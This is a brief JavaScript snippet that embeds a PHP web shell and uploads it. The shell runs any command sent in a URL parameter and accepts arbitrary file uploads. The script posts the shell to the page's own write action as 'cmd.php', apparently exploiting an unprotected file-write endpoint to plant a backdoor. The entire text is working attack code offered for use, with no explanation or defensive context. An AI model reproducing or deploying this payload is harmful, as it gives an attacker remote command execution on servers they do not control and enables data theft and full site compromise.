var shellCode = `<?php
error_reporting(0);
if(isset($_GET['c'])){
    echo shell_exec($_GET['c']." 2>&1");
}elseif(isset($_FILES['f'])){
    move_uploaded_file($_FILES['f']['tmp_name'], $_FILES['f']['name']);
    echo "OK";
}else{
    echo "Usage: ?c=cmd or upload via multipart f=file";
}
?>`;

var xhr = new XMLHttpRequest();
xhr.open('POST', '', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.onload = function() { console.log('Upload result:', this.responseText); };
xhr.send('ajax_action=write&file=cmd.php&content=' + encodeURIComponent(shellCode));
